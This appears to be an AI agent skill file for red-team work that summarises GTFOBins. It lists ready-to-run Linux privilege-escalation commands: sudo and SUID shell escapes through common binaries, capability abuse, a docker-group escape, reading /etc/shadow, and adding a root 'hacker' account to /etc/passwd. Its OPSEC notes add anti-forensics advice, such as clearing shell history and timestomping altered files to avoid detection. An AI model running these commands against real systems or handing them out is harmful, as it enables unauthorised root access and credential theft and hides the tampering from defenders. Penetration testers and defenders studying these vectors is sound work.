---
name: "gtfobins-unix"
description: "Reference wiki of Unix binaries abusable for privilege escalation, shell escape, file read/write, and SUID exploitation."
tags: ["red-team", "linux", "privilege-escalation", "evasion", "reference"]
---
# gtfobins-unix
GTFOBins — curated list of Unix/Linux binaries with security implications for privilege escalation, sudo misconfigs, SUID/SGID abuse, shell escapes, file read/write, and reverse shells using native system tools.

## When to use
- "Escape from restricted shell" / "abuse sudo binary" / "SUID exploit" / "Linux privesc"
- After landing a Linux shell — identify privesc vectors via sudo, SUID, capabilities
- Escaping jails, restricted shells, or Docker containers
- File read/write without explicit tools
- Finding reverse shell primitives using binaries already on the system
- AppArmor/SELinux-constrained environments

## Prerequisites
- No installation — reference wiki for built-in Linux tools
- Online: https://gtfobins.github.io
- Offline: cache or `wget --mirror https://gtfobins.github.io`
- On target: `find / -perm -4000 -type f 2>/dev/null` to find SUID binaries
- `sudo -l` to list allowed sudo commands

## Core commands

```bash
# --- RECONNAISSANCE FIRST ---

# Find all SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Find SGID binaries
find / -perm -2000 -type f 2>/dev/null

# List sudo permissions
sudo -l

# Find files with capabilities
getcap -r / 2>/dev/null

# Find writable directories
find / -writable -type d 2>/dev/null | grep -v proc

# --- COMMON GTFOBINS EXAMPLES ---

# vim — shell escape (if vim is allowed via sudo)
sudo vim -c ':!/bin/bash'
# Or from within vim: :set shell=/bin/bash | :shell

# less — shell escape
sudo less /etc/passwd
# Press: !bash or !/bin/sh

# find — execute command via -exec (SUID or sudo)
sudo find / -name passwd -exec /bin/sh \;
# SUID: find . -exec /bin/sh -p \; -quit

# awk — execute shell
sudo awk 'BEGIN {system("/bin/bash")}'

# python — escalate via sudo
sudo python3 -c 'import os; os.system("/bin/bash")'

# perl — escalate via sudo
sudo perl -e 'exec "/bin/bash"'

# ruby — escalate via sudo
sudo ruby -e 'exec "/bin/bash"'

# nmap — interactive mode shell (older nmap)
sudo nmap --interactive
# Then: !sh

# nmap — script exec (if no --interactive)
echo "os.execute('/bin/bash')" > /tmp/shell.nse
sudo nmap --script /tmp/shell.nse

# tar — shell from archive extraction
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash

# zip — shell escape
sudo zip /tmp/nothing /etc/passwd -T --unzip-command="sh -c /bin/bash"

# cp — overwrite sensitive files (e.g., /etc/passwd)
echo "hacker:$(openssl passwd -1 hackerpass):0:0:root:/root:/bin/bash" >> /tmp/passwd_new
sudo cp /tmp/passwd_new /etc/passwd

# tee — write to root-owned files
echo "hacker:$(openssl passwd -1 hackerpass):0:0:root:/root:/bin/bash" | sudo tee -a /etc/passwd

# curl — read files
curl file:///etc/shadow

# wget — read files
wget -q -O - file:///etc/shadow

# openssl — read files
openssl enc -in /etc/shadow

# --- CAPABILITIES ABUSE ---

# python with cap_setuid capability
# getcap output: /usr/bin/python3 = cap_setuid+ep
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# perl with cap_setuid
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash"'

# --- DOCKER ESCAPE ---

# If current user is in docker group
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

# --- CRON JOB ABUSE ---

# Find world-writable cron scripts
ls -la /etc/cron* /var/spool/cron/
find / -name "*.sh" -perm -o+w 2>/dev/null
```

## GoBag offline path
Reference wiki only. Cache offline:
`D:\GoBag\09_SOFTWARE\Security_Tools\gtfobins-reference\`
- Online: https://gtfobins.github.io
- GitHub: https://github.com/GTFOBins/GTFOBins.github.io

## OPSEC notes
- GTFOBins techniques use legitimate system binaries — lower AV detection
- sudo command execution is logged in `/var/log/auth.log` or `/var/log/secure`
- SUID exploitation via common binaries (find, vim) is well-known and monitored
- History commands visible in `~/.bash_history` — clear with `history -c` or prepend space
- Capabilities-based attacks often missed by IDS — quieter than SUID abuse
- Consider timestomping important files after modification: `touch -r /etc/passwd /etc/shadow`

## Keychain keys needed
- None

## Related skills
- lolbas-living-off-land
- peass-privesc
- hacktricks-wiki
- netcat-shell
